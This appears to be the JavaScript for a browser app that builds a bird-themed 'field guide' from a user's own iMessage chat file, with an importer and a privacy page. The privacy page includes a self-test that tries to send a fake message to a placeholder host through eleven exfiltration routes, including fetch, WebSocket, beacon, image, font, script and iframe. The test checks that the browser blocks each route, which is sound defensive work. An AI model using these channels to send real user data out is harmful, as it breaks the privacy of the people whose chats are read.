/* Cover, importer and safety page. */
const LOCK = () => s('svg', { viewBox: '0 0 16 16', 'aria-hidden': 'true' }, s('path', { d: 'M4 7V5a4 4 0 0 1 8 0v2h1v7H3V7zm2 0h4V5a2 2 0 0 0-4 0z', fill: 'currentColor' }));
// Leaving a friend's guide to open your own chat starts from a blank page, so the two never mix.
const go = view => { if (view === 'import' && S.shared) { S = blank(); seq++; } S.view = view; S.error = null; render('top'); };
const topBar = () => h('div', { class: 'wrap top' }, h('button', { class: 'brand', type: 'button', onclick: () => go('home') }, 'Field guide'),
  h('div', { class: 'row' }, S.view !== 'safety' && h('button', { class: 'link', type: 'button', onclick: () => go('safety') }, 'How we keep it private'), S.report && S.view !== 'book' && h('button', { class: 'link', type: 'button', onclick: () => go('book') }, 'Back to the guide')));

/* The seven friends from the sample chat: bird, name, species, what they're known for, then where they sit. */
const COVER = [['rooster', 'Priya', 'rooster', 'starts the plans', 120, 264, 304], ['canary', 'Bea', 'canary', 'ray of sunshine', 310, 279, 318], ['mallard', 'Theo', 'mallard', 'ducks out', 496, 286, 325], ['pigeon', 'You', 'homing pigeon', 'gets the message there', 676, 284, 323],
  ['grouse', 'Dani', 'red grouse', 'certified hater', 858, 274, 314], ['flamingo', 'Marcus', 'flamingo', 'always says maybe', 1036, 257, 298], ['woodpecker', 'Kofi', 'downy woodpecker', 'always down', 1226, 178, 304]];
function coverWire(land) {
  return h('div', { class: 'wirebox', tabindex: 0, role: 'group', 'aria-label': 'Birds on a wire' }, s('svg', { viewBox: '0 0 1360 400', role: 'img', 'aria-label': 'Seven friends drawn as birds on a telephone wire: ' + COVER.map(c => `${c[1]} the ${c[2]}, ${c[3]}`).join('. ') },
    s('g', { fill: 'none', stroke: INK, 'stroke-width': 3.5 }, s('path', { d: 'M0 250Q590 330 1184 235' }), s('path', { d: 'M1200 235Q1280 262 1360 264' })),
    s('path', { fill: '#5B4030', d: 'M1184 6H1210V400H1184ZM1130 26H1264V40H1130Z' }), s('path', { fill: INK, d: 'M1138 12H1150V26H1138ZM1244 12H1256V26H1244Z' }),
    COVER.map(([bird, , , , x, y], i) => s('g', { transform: `translate(${x} ${y}) scale(1.35)` }, s('g', { class: land && 'land', css: { 'animation-delay': i * 80 + 'ms' } }, Birds.shapes(bird)))),
    COVER.map(([bird, name, kind, trait, x, , y]) => s('g', { transform: `translate(${x} ${y})`, 'text-anchor': bird === 'woodpecker' ? 'start' : 'middle' }, s('text', { class: 'n' }, name), s('text', { class: 'l', y: 25, css: kind.length > 14 ? { 'font-size': '17px' } : {} }, kind), s('text', { y: 49 }, trait)))));
}
/* One duck seen from three distances, one for each privacy setting. */
const DUCK = 'M-46-30C-58-34-70-44-74-56C-66-54-62-58-58-62C-44-54-10-56 9-54C12-66 18-72 18-82C18-100 46-102 50-88C56-88 62-82 74-80C78-76 70-72 60-72C48-72 40-62 37-50C42-40 40-10 0-6C-34-6-46-20-46-30Z';
const VIEWS = {
  numbers: () => [s('path', { d: DUCK, fill: INK, transform: 'scale(.62)' }), s('path', { d: 'M-150-2H150', stroke: INK, 'stroke-width': 2.5 })],
  gist: () => [s('path', { d: 'M-62-126A76 76 0 1 0-62 26A76 76 0 0 0 0-6A76 76 0 1 0 0-94A76 76 0 0 0-62-126Z', fill: SKY }), s('g', { transform: 'translate(-4 0) scale(1.05)' }, Birds.shapes('mallard'))],
  receipts: () => s('g', { transform: 'translate(-112 236) scale(3.7)' }, Birds.shapes('mallard'))
};
const viewPic = k => s('svg', { viewBox: '-150 -130 300 160', class: 'view', 'aria-hidden': 'true', css: k === 'gist' ? { background: INK } : {} }, VIEWS[k]());
const cap = t => t[0].toUpperCase() + t.slice(1);

function home() {
  const first = !home.done; home.done = true;
  const key = (id, trait) => h('li', {}, Birds.icon(id), h('div', {}, h('b', {}, cap(Birds.LIST[id].name)), trait));
  return [
    h('section', { class: 'cover sky' }, topBar(),
      h('div', { class: 'wrap' }, h('h1', {}, 'A field guide to your iMessage group chat'),
        h('div', { class: 'say' }, S.erased && h('p', { class: 'note', role: 'status' }, S.erased),
          h('p', { class: 'lead' }, 'Find out who starts the plans, who always says maybe, and who ducks out. With just two of you, it\'s a side by side instead. Big groups work too, up to 250 people.'),
          h('p', {}, h('strong', {}, 'This is for seeing your own iMessages, so you need your own Messages file.'), guessOS() === 'phone' ? ' That file is on a Mac or a PC, so you\'ll need one of those. On this phone you can look around the sample, or open a guide a friend made.' : ' The birds you see here are just a sample.'),
          LOCKED.length > 0 && h('div', { class: 'note', css: { margin: 0 } }, h('p', {}, h('strong', {}, 'Did a friend send you a password?'), ' Open the guide they made. It works on any phone, no Messages file needed.'), h('button', { class: 'btn go', type: 'button', css: { 'margin-top': '12px' }, onclick: () => unlockDialog() }, 'Open a friend\'s guide')),
          h('div', { class: 'row' }, h('button', { class: LOCKED.length ? 'btn' : 'btn go', type: 'button', onclick: () => go('import') }, 'Use my own chat'), h('button', { class: 'btn', type: 'button', onclick: () => openSample() }, 'See the sample chat'), !LOCKED.length && !ONLINE && h('button', { class: 'link', type: 'button', onclick: () => unlockDialog() }, 'Open a friend\'s guide')),
          h('p', { class: 'small' }, h('strong', {}, 'Your texts stay on your computer.'), ' Your file is opened right here in your browser. It is never uploaded.', why('Everything runs inside your browser. This page is blocked from contacting any website, so it has no way to send your chats to us or anyone else.', true)))),
      coverWire(first)),
    h('section', { class: 'ochre page' }, h('div', { class: 'wrap' }, h('h2', {}, 'How to see your own chat'),
      h('p', { class: 'lead' }, 'It reads your iMessage history, counts who does what, and turns everyone in the chat into a bird.'),
      h('div', { class: 'trio' },
        h('div', {}, h('h3', {}, '1. Get your Messages file'), h('p', {}, 'Your Mac keeps your iMessages in a file called chat.db. On a Windows PC, you can use an iPhone backup. We show you where to look.')),
        h('div', {}, h('h3', {}, '2. Open it on your computer'), h('p', {}, 'Drop the file in. It opens right here on your computer and is never uploaded.')),
        h('div', {}, h('h3', {}, '3. Pick a chat'), h('p', {}, 'Choose one and you get its field guide. A group gets birds and awards. Two people get a side by side. A huge group gets the bigger picture.'))),
      h('p', { css: { 'margin-top': '34px' } }, h('strong', {}, 'Made for iMessage.'), ' Green-bubble texts in Apple\'s Messages app count too. It can\'t read WhatsApp, Instagram or other chat apps.'),
      h('div', { class: 'row', css: { 'margin-top': '24px' } }, h('button', { class: 'btn', type: 'button', onclick: () => go('import') }, 'Show me how to get the file')))),
    h('section', { class: 'paper page' }, h('div', { class: 'wrap' }, h('h2', {}, 'Which bird are you?'), h('p', { class: 'lead' }, 'You get your bird for how you text. Win the award and the bird is yours.'),
      h('ul', { class: 'key' }, AWARD_ORDER.map(id => key(AWARDS[id].bird, AWARDS[id].trait)), key('pigeon', 'gets the message there'), key('sparrow', 'always around')))),
    h('section', { class: 'moss page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What goes in the guide'),
      h('div', { class: 'trio' },
        h('div', {}, h('h3', {}, 'Superlatives'), h('p', {}, 'Most likely to cancel. Class clown. Certified hater. Guess who won first, then see the proof.')),
        h('div', {}, h('h3', {}, 'Who flocks together'), h('p', {}, 'A map of who answers who, plus the other group chats you share.')),
        h('div', {}, h('h3', {}, 'Field notes'), h('p', {}, 'Every number behind it, for any dates you pick. Sort it, or copy it into a spreadsheet.'))),
      h('p', { class: 'lead', css: { 'margin-top': '34px' } }, 'It uses sentiment analysis to tell the happy texts from the complaints and the everyday stuff. That\'s a small AI model, and it runs right here in your browser.'))),
    h('section', { class: 'pine page' }, h('div', { class: 'wrap' }, h('h2', {}, 'You decide how close it looks'), h('p', { class: 'lead' }, 'Pick one before you open your chat. All three run on your computer and nowhere else.'),
      h('div', { class: 'trio' }, Object.entries(MODES).map(([k, m]) => h('div', {}, viewPic(k), h('h3', {}, m.name + (k === 'gist' ? ' (our pick)' : '')), h('p', {}, m.far)))),
      h('div', { class: 'row', css: { 'margin-top': '36px' } }, h('button', { class: 'btn', type: 'button', onclick: () => go('safety') }, 'See exactly how it stays private'))))
  ];
}

/* ---------- importer ---------- */
const guessOS = () => /Windows/i.test(navigator.userAgent) ? 'win' : /iPhone|iPad|Android/i.test(navigator.userAgent) ? 'phone' : 'mac';
const contactsWhy = () => why('We only use it to match phone numbers and emails to names. Birthdays, addresses, notes and photos in the file are skipped.', true);
const isContacts = name => /\.vcf$/i.test(name) || /^31bb7ba8/i.test(name) || /^AddressBook.*\.sqlitedb$/i.test(name);
const plusContacts = x => { const same = c => c.name === x.name && c.size === x.size && c.lastModified === x.lastModified; const had = (S.files && S.files.contacts) || []; return [...had.filter(c => !same(c)), x]; };
const copyBit = t => { const b = h('button', { class: 'link tight', type: 'button', onclick: async () => { b.textContent = await copyText(t) ? 'Copied' : 'Select it and copy by hand'; } }, 'Copy that'); return b; };
const STEPS = {
  mac: () => [h('ol', {},
      h('li', {}, 'Quit Messages (', h('kbd', {}, 'Cmd Q'), ') so the file is up to date.'),
      h('li', {}, 'In Finder press ', h('kbd', {}, 'Shift Cmd G'), ', paste ', h('code', {}, '~/Library/Messages'), ' and hit return. ', copyBit('~/Library/Messages')),
      h('li', {}, 'Hold ', h('kbd', {}, 'Option'), ' and drag ', h('code', {}, 'chat.db'), ' to your Downloads. That makes a copy, so the original is never touched. (Not the Desktop, because iCloud may upload what\'s there.) Do the same with ', h('code', {}, 'chat.db-wal'), ' if you see it. It holds your newest texts.'),
      h('li', {}, 'Drop the copies below.')),
    h('div', {}, h('h3', {}, 'Get everyone\'s names too'), h('p', {}, 'Messages only saves phone numbers. The names are in your contacts. Open Contacts, select everyone (', h('kbd', {}, 'Cmd A'), '), then File, Export, Export vCard. Drop that file in too.', contactsWhy()),
      h('p', { class: 'note small' }, h('strong', {}, 'Missing older texts?'), ' Your Mac only has what it has synced. On both your iPhone and Mac, turn on Messages in iCloud, then give it time to finish.'))],
  win: () => [h('ol', {},
      h('li', {}, 'Install Apple Devices from the Microsoft Store and plug in your iPhone.'),
      h('li', {}, 'Choose to back up to this computer. Leave ', h('strong', {}, 'Encrypt local backup'), ' off, or the file can\'t be read.'),
      h('li', {}, 'When it finishes, open File Explorer and paste ', h('code', {}, '%USERPROFILE%\\Apple\\MobileSync\\Backup')),
      h('li', {}, 'Open the newest folder, then the folder named ', h('code', {}, '3d'), '. Find the file starting ', h('code', {}, '3d0d7e5f'), ' and drop it below.'),
      h('li', {}, 'For names instead of numbers, go back and open the folder named ', h('code', {}, '31'), '. Drop in the file starting ', h('code', {}, '31bb7ba8'), ' too.', contactsWhy())),
    h('div', {}, h('p', { class: 'note small' }, h('strong', {}, 'Delete that backup after.'), ' An unencrypted backup is a full, readable copy of your phone. Once your guide is made, delete it or turn encryption back on.'),
      h('p', { class: 'small', css: { 'margin-top': '16px' } }, 'If you use iTunes instead, the folder is ', h('code', {}, '%APPDATA%\\Apple Computer\\MobileSync\\Backup'), '.'))],
  phone: () => [!ONLINE && h('div', {}, h('h3', {}, 'Easiest: get it from a friend'), h('p', {}, 'If someone in the chat has a Mac, they can make the guide and send you a locked copy. It opens right here on your phone.'), h('button', { class: 'btn', type: 'button', css: { 'margin-top': '14px' }, onclick: () => unlockDialog() }, 'Open a friend\'s guide')),
    h('div', {}, h('h3', {}, 'To make your own, you\'ll need a computer'), h('p', {}, 'Every iPhone keeps this file, but Apple doesn\'t let any app open it on the phone. A Mac that gets your texts is the easiest way. A Windows PC works too, using a backup.')),
    h('div', {}, h('p', { class: 'note small' }, h('strong', {}, 'Careful with apps that say otherwise.'), ' Anything that promises to read your iMessages straight from the phone is asking you to forward, screenshot or upload them.'))]
};
// Looks at the first few letters of each file, so a photo or the wrong file is turned away here and not two steps later.
async function takeFiles(list) {
  const f = { ...(S.files || {}) }, view = S.view; let bad = null, good = 0;
  for (const x of [...list]) {
    if (/-shm$/i.test(x.name)) continue;
    let top = ''; try { top = await x.slice(0, 16).text(); } catch (e) { bad = 'unreadable'; continue; }
    if (/-wal$/i.test(x.name)) f.wal = x;
    else if (isContacts(x.name) || /^\s*BEGIN:VCARD/i.test(top)) f.contacts = plusContacts(x);
    else if (top.startsWith('SQLite format 3')) f.db = x;
    else { bad = /^3d0d7e5f/i.test(x.name) ? 'not-sqlite' : 'wrong-kind'; continue; }
    good++;
  }
  if (S.view !== view || S.busy) return;
  if (good) { S.files = f; S.rooms = null; }
  S.error = bad; render('drop');
}
/* Turning numbers into names. Works before or after a chat is open. */
function namesDialog() {
  const box = dialog('priv'), said = h('p', { class: 'note bad', role: 'alert', hidden: true }), open = !!S.rooms;
  const add = x => {
    if (!x) return;
    const contacts = plusContacts(x);
    if (!open) { S.files = { ...(S.files || {}), contacts }; box.close(); render('drop'); return; }
    said.hidden = true;
    S.naming = n => {
      if (!n) { put(said, 'We couldn\'t find any new phone numbers or emails in that file. On a Mac, pick Export vCard, not Contacts Archive.'); said.hidden = false; return; }
      S.files = { ...S.files, contacts }; box.close();
    };
    Engine.send({ type: 'names', contacts });
  };
  const input = h('input', { type: 'file', id: 'namesfile', hidden: true, onchange: e => { add(e.target.files[0]); e.target.value = ''; } });
  const steps = (S.os || guessOS()) === 'win'
    ? [h('li', {}, 'Go back to the iPhone backup folder where you found your Messages file.'), h('li', {}, 'Open the folder named ', h('code', {}, '31'), ' and find the file starting ', h('code', {}, '31bb7ba8'), '.'), h('li', {}, 'Choose it below.')]
    : [h('li', {}, 'On your Mac, open Contacts and press ', h('kbd', {}, 'Cmd A'), ' to select everyone.'), h('li', {}, 'Click File, Export, Export vCard. Save it to your Downloads.'), h('li', {}, 'Choose that file below.')];
  put(box, h('button', { class: 'close', type: 'button', 'aria-label': 'Close', onclick: () => box.close() }, '×'), h('h2', {}, 'Turn numbers into names'),
    h('p', { css: { 'margin-top': '10px' } }, 'Messages only saves phone numbers. The names are in your contacts, and your browser won\'t let a page open those by itself. Add your contacts once and everyone in them gets named.'),
    h('div', { class: 'how', css: { 'grid-template-columns': '1fr' } }, h('ol', {}, steps)), said, input,
    h('div', { class: 'row', css: { 'margin-top': '20px' } }, h('button', { class: 'btn go', type: 'button', onclick: () => input.click() }, 'Choose contacts file')),
    h('p', { class: 'small', css: { 'margin-top': '14px' } }, 'It opens right here and is never uploaded.', contactsWhy(), S.view === 'book' && ' Only missing one or two? Click their bird and type a name.'));
  box.showModal();
}
// What to say about people who still show up as numbers.
const numbersNote = () => S.added === null ? 'People show up as numbers because Messages doesn\'t save names.'
  : !S.added ? 'We couldn\'t find any phone numbers or emails in that contacts file.'
  : `Your contacts named ${num(S.named)} of ${plural(S.named + S.unnamed, 'person', 'people')}. The rest aren't in that file.`;
function modePicker(name, onPick) {
  return h('div', { class: 'modes', role: 'radiogroup', 'aria-label': 'How much it reads' }, Object.entries(MODES).map(([k, m]) => h('label', { class: 'mode' },
    h('input', { type: 'radio', name, value: k, checked: S.mode === k, 'aria-label': m.name + '. ' + m.line, onchange: () => onPick(k) }),
    viewPic(k), h('strong', {}, m.name), h('p', {}, m.far), h('ul', {}, m.list.map(([y, t]) => h('li', { class: y ? 'y' : 'n' }, t))), h('span', { class: 'tag' }, m.tag))));
}
function importer() {
  S.os = S.os || guessOS();
  const f = S.files;
  const input = h('input', { type: 'file', multiple: true, id: 'file', hidden: true, onchange: e => takeFiles(e.target.files) });
  const drop = h('div', { class: 'drop', id: 'drop' }, input,
    h('h3', {}, f ? 'Ready when you are' : 'Drop chat.db here'),
    f ? h('div', { class: 'files' }, f.db ? h('span', {}, 'Messages: ' + f.db.name) : h('span', {}, 'Still need your Messages file'), f.wal && h('span', {}, 'Latest texts: ' + f.wal.name), f.contacts ? h('span', {}, 'Contacts: ' + f.contacts.map(c => c.name).join(', ')) : f.db && h('span', { class: 'small' }, 'No contacts yet, so people will show up as numbers. ', h('button', { class: 'link', type: 'button', onclick: namesDialog }, 'Add names')))
      : h('p', {}, 'Add chat.db-wal and your contacts file at the same time if you have them.'),
    h('div', { class: 'row' }, h('button', { class: f && f.db ? 'btn' : 'btn go', type: 'button', onclick: () => input.click() }, f ? 'Add another file' : 'Choose files'), f && f.db && h('button', { class: 'btn go', type: 'button', onclick: openFiles }, 'Find my chats')),
    h('p', { class: 'small' }, 'This opens the file where it is. It does not upload it. Want proof? Turn off your wifi first, and it all still works.', why('Your browser hands the app read-only access to the file you picked. It can\'t change it, can\'t see any other file, and can\'t reach the internet.', true)));
  drop.addEventListener('dragover', e => { e.preventDefault(); drop.classList.add('over'); });
  drop.addEventListener('dragleave', () => drop.classList.remove('over'));
  drop.addEventListener('drop', e => { e.preventDefault(); drop.classList.remove('over'); takeFiles(e.dataTransfer.files); });

  const rows = (S.demo ? [] : S.rooms || []).map((r, k) => [roomName(r, k) + ' ' + (S.show === 'names' ? r.people.slice(0, 40).map(p => p.name).join(' ') : ''), h('li', {}, h('button', { type: 'button', disabled: r.tooBig, onclick: () => pickRoom(r.id) },
    h('span', {}, h('b', {}, roomName(r, k)), h('span', { class: 'small' }, r.tooBig ? `${num(r.size)} people. The limit is 250.` : r.group ? `${r.size} people` : 'Just the two of you')),
    h('span', { class: 'when small' }, r.last ? 'Last text ' + day(r.last) : ''), h('span', { class: 'c' }, num(r.count))))]);
  const chats = S.rooms && h('section', { class: 'paper page', id: 'chats' }, h('div', { class: 'wrap' }, h('h2', {}, 'Pick a chat'),
    h('p', { class: 'lead' }, 'We found ', plural(S.rooms.length, 'chat'), '. No texts have been opened yet. Only the one you pick will be. The number beside each one counts its texts and reactions.', why('This list is built from who is in each chat and how many texts it has. The words are not touched until you choose.', true)),
    S.unnamed > 0 && h('div', { class: 'note row', id: 'numbers' }, h('span', {}, numbersNote()), h('button', { class: 'btn', type: 'button', onclick: namesDialog }, S.added ? 'Add more contacts' : 'Add names')),
    h('label', { class: 'row', css: { 'margin-top': '18px' } }, 'Only read texts from', h('select', { class: 'field', onchange: e => { S.since = Number(e.target.value); S.sinceDays = e.target.selectedIndex; } },
      [['all of it', 0], ['the past year', 365], ['the past 2 years', 730], ['the past 6 months', 182]].map(([t, d], i) => h('option', { value: d ? Date.now() - d * DAY : 0, selected: S.sinceDays === i }, t)))),
    rows.length > 12 && h('div', { css: { 'margin-top': '18px' } }, finder('Find a chat or a person', rows)),
    h('ul', { class: 'chats' }, rows.map(r => r[1])),
    S.hidden > 0 && h('p', { class: 'small', css: { 'margin-top': '16px' } }, `This lists your ${num(S.rooms.length)} busiest chats. ${plural(S.hidden, 'quieter one isn\'t', 'quieter ones aren\'t')} shown.`)));

  // Someone on a phone finds out before they've picked settings, not after.
  const onPhone = guessOS() === 'phone' && h('div', { class: 'note', css: { 'margin-top': 0 } }, h('p', {}, h('strong', {}, 'You\'ll need a computer for this part.'), ' Apple doesn\'t let any app or website read your iMessages on the phone itself. You can still look around the sample here, or open a guide a friend made.'), h('div', { class: 'row', css: { 'margin-top': '12px' } }, h('button', { class: 'btn go', type: 'button', onclick: () => openSample() }, 'See the sample chat'), !ONLINE && h('button', { class: 'btn', type: 'button', onclick: () => unlockDialog() }, 'Open a friend\'s guide')));
  return [h('div', { class: 'sky' }, topBar(), h('div', { class: 'wrap page', css: { 'padding-top': '20px' } }, h('div', { class: 'steps' }, onPhone,
      h('section', { class: 'step' }, h('h1', {}, 'Make your field guide'), h('p', { class: 'lead' }, 'First, how close can it look?'), modePicker('mode', k => { S.mode = k; if (S.rooms && !S.demo) { S.rooms = null; render(); } })),
      h('section', { class: 'step' }, h('h2', {}, 'Get your Messages file'), h('p', { class: 'lead' }, 'This is where Apple keeps your iMessages. The guide is built from your own copy, so you need this file to see your own chat.'),
        h('div', { class: 'seg', role: 'group', 'aria-label': 'Your computer', css: { width: 'fit-content', 'margin-top': '14px' } }, [['mac', 'Mac'], ['win', 'Windows'], ['phone', 'Just an iPhone']].map(([k, t]) => h('button', { type: 'button', 'data-k': 'os' + k, 'aria-pressed': String(S.os === k), onclick: () => { S.os = k; render(); } }, t))),
        h('div', { class: 'how' }, STEPS[S.os]())),
      h('section', { class: 'step' }, h('h2', {}, 'Drop it in'), S.error && h('p', { class: 'note bad', role: 'alert' }, ERRORS[S.error] || ERRORS.unknown), drop)))),
    !S.demo && chats];
}

/* ---------- safety ---------- */
const PROMISES = [
  ['Your chats never leave your computer', 'Your browser blocks this page from contacting any website. Your file is opened where it is, and there is no upload.', 'Once the page has loaded, turn off your wifi. Everything still works. Or run the live test below.'],
  ['Texts are read in a sealed room', 'A separate, walled-off part of the app opens the file. Only counts, names and single words from our own list of common words and slang are allowed out. Anything else is stopped at the door.', 'In Just the numbers, it never even asks the file for the words.'],
  ['Only the chat you pick is opened', 'The list of chats is built from names and counts. The words in every other chat stay unread.', 'Set a date limit too, and older texts are thrown away as they\'re read.'],
  ['Nothing is saved', 'No cookies, no browser storage, no history. Close the tab and it\'s gone. Step away for 30 minutes and it clears itself. The only files it makes are ones you click to save.', 'Hit "Erase everything" any time in the privacy menu.'],
  ['No borrowed code', 'Most apps are built from hundreds of other people\'s packages, any of which can go bad. This one has none. No analytics, no ads. The mood model is a small one built into the file, so no AI company sees a thing.', 'It\'s one readable file. Anyone can open it and check.'],
  ['Your file can\'t be changed', 'The app gets read-only access to the copy you dropped in, and it can\'t see any other file.', 'You\'re working from a copy anyway, so the original stays put.']
];
const LIMITS = [
  ['A computer that already has malware', 'If something bad is on your machine, it can read your Messages file with or without us.'],
  ['Browser extensions', 'Some extensions can see every page you open, this one included. A private window turns most of them off.'],
  ...(ONLINE ? [['The site around this page', 'It\'s hosted on claude.ai. This app doesn\'t hand it your chat, but comments left on the page are saved there and can include the part of the page they point to. So don\'t comment on your own guide.']] : []),
  ['The copy you made', 'That copy of chat.db is your whole text history.  Delete it and empty the Trash when you\'re done.'],
  ['Screenshots', 'Once a page is in the group chat, it\'s out there. Switch names to initials or hidden first.'],
  ...(ONLINE ? [] : [['Who you give the password to', 'A locked guide opens for anyone with the file and the password, and you can\'t take it back. It holds names, counts and the single words in the word clouds, never whole texts or phone numbers.']]),
  ['Your friends didn\'t sign up', 'They\'re in your chat, but they never picked a privacy setting. Be kind, and ask before you post it anywhere public.'],
  ['No outside audit yet', 'We tested this hard ourselves, but no independent security firm has reviewed it. We\'ll say so here when that changes.'],
  ['Mood is a guess', 'A small AI model makes the call on each text, and it gets some wrong, sarcasm most of all. Trust it over hundreds of texts, not one. Don\'t start a fight over it.']
];
function safety() {
  const out = h('ul', { class: 'tries', 'aria-live': 'polite' }, LEAKS.map(l => h('li', {}, l.name, h('b', {}, 'Not run yet'))));
  const btn = h('button', { class: 'btn go', type: 'button', onclick: () => leakTest(out, btn) }, 'Test it with a fake message');
  return [
    h('div', { class: 'sky' }, topBar(), h('div', { class: 'wrap page', css: { 'padding-top': '24px' } },
      h('h1', { css: { 'max-width': '15ch' } }, 'We can\'t read your chats'), h('p', { class: 'lead' }, 'The app is built so there is nowhere for your texts to go. Here is what it does, and how to check each part yourself.'),
      h('div', { css: { 'margin-top': '44px' } }, h('div', { class: 'promise first' }, h('span', {}, 'What you get'), h('span', {}, 'How it works'), h('span', {}, 'How to check')),
        PROMISES.map(([a, b, c]) => h('div', { class: 'promise' }, h('h3', {}, a), h('p', {}, b), h('p', {}, c)))))),
    h('section', { class: 'pine page' }, h('div', { class: 'wrap test' },
      h('div', {}, h('h2', {}, 'Watch it fail to leak'), h('p', { class: 'lead' }, `This button makes the app try to get a fake message out ${LEAKS.length} different ways. Your browser should refuse every one.`), h('div', { class: 'row', css: { 'margin-top': '24px' } }, btn)),
      out)),
    h('section', { class: 'paper page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What each setting reads'), h('div', { class: 'scroll', css: { 'margin-top': '26px' } }, h('table', { class: 'cmp' },
      h('thead', {}, h('tr', {}, h('th', { scope: 'col' }, 'From the chat you pick'), Object.values(MODES).map(m => h('th', { scope: 'col' }, m.name)))),
      h('tbody', {}, [['Who sent it and when', 'Yes', 'Yes', 'Yes'], ['Reactions, and whether there was a photo', 'Yes', 'Yes', 'Yes'], ['The words', 'Never opened', 'Read once, scored, dropped', 'Read once, scored, dropped'], ['Common words, for the word clouds', 'No', 'Counted, one word at a time', 'Counted, one word at a time'], ['Short quotes', 'No', 'No', 'A few, until you close the tab'], ['The photos themselves', 'No', 'No', 'No'], ['Any other chat', 'Names and counts', 'Names and counts', 'Names and counts']].map(r => h('tr', {}, h('th', { scope: 'row' }, r[0]), r.slice(1).map(x => h('td', {}, x))))))))),
    h('section', { class: 'moss page' }, h('div', { class: 'wrap' }, h('h2', {}, 'What we can\'t protect you from'), h('ul', { class: 'limits' }, LIMITS.map(([a, b]) => h('li', {}, h('h3', {}, a), h('p', {}, b)))),
      h('div', { class: 'row', css: { 'margin-top': '20px' } }, h('button', { class: 'btn go', type: 'button', onclick: () => S.report ? go('book') : go('import') }, S.report ? 'Back to the guide' : 'Use my own chat'))))
  ];
}

/* The live test. Each try carries a fake line of text to an address that can't exist, and
 * only counts as blocked when the browser itself reports that it refused. */
const NOWHERE = 'https://leak-test.invalid/';
const LEAKS = [
  { name: 'Send it to a website', tag: 'a', run: u => fetch(u, { method: 'POST', body: 'fake text', mode: 'no-cors' }).catch(() => {}) },
  { name: 'Send it the old way', tag: 'b', run: u => { const x = new XMLHttpRequest(); x.open('POST', u); x.send('fake text'); } },
  { name: 'Open a live connection', tag: 'c', run: u => { new WebSocket(u.replace('https', 'wss')); } },
  { name: 'Send it quietly on the way out', tag: 'd', run: u => { navigator.sendBeacon(u, 'fake text'); } },
  { name: 'Hide it in a picture link', tag: 'e', run: u => { new Image().src = u; } },
  { name: 'Hide it in a font link', tag: 'f', run: u => new FontFace('leak', `url(${u})`).load().catch(() => {}) },
  { name: 'Load a stranger\'s code', tag: 'g', run: u => { try { document.head.append(h('script', { src: u })); } catch (e) { return true; } } },
  { name: 'Open a page inside the page', tag: 'h', run: u => { const f = h('iframe', { src: u, hidden: true }); document.body.append(f); setTimeout(() => f.remove(), 900); } },
  { name: 'Open a new tab', tag: 'i', run: u => { try { return window.open(u) === null; } catch (e) { return true; } } },
  { name: 'Save it in the browser for later', tag: 'j', run: () => { try { window.localStorage.setItem('leak', '1'); window.localStorage.removeItem('leak'); return false; } catch (e) { return true; } } },
  { name: 'Break out of the sealed reader', tag: 'k', run: () => new Promise(ok => { S.probed = m => ok(m.gone === m.of); Engine.send({ type: 'probe' }); setTimeout(() => ok(false), 3000); }) }
];
async function leakTest(list, btn) {
  btn.disabled = true; let caught = 0;
  const seen = new Set(), on = e => { for (const l of LEAKS) if (String(e.blockedURI).includes('//' + l.tag + '.leak-test.invalid')) seen.add(l.tag); };
  document.addEventListener('securitypolicyviolation', on);
  for (let i = 0; i < LEAKS.length; i++) {
    const l = LEAKS[i], cell = list.children[i].querySelector('b'); cell.textContent = 'Trying';
    let direct; try { direct = await l.run(NOWHERE.replace('//', '//' + l.tag + '.')); } catch (e) { direct = undefined; }
    await new Promise(r => setTimeout(r, 170));
    const ok = direct === true || seen.has(l.tag); if (ok) caught++;
    cell.textContent = ok ? 'Blocked' : 'Not blocked'; cell.className = ok ? '' : 'bad';
  }
  document.removeEventListener('securitypolicyviolation', on);
  btn.disabled = false; btn.textContent = caught === LEAKS.length ? `${caught} of ${LEAKS.length} blocked. Run it again` : 'Run it again';
  if (caught < LEAKS.length) list.append(h('li', {}, 'Your browser let one through. Don\'t use real chats here. Try the latest Chrome, Safari or Firefox.'));
}
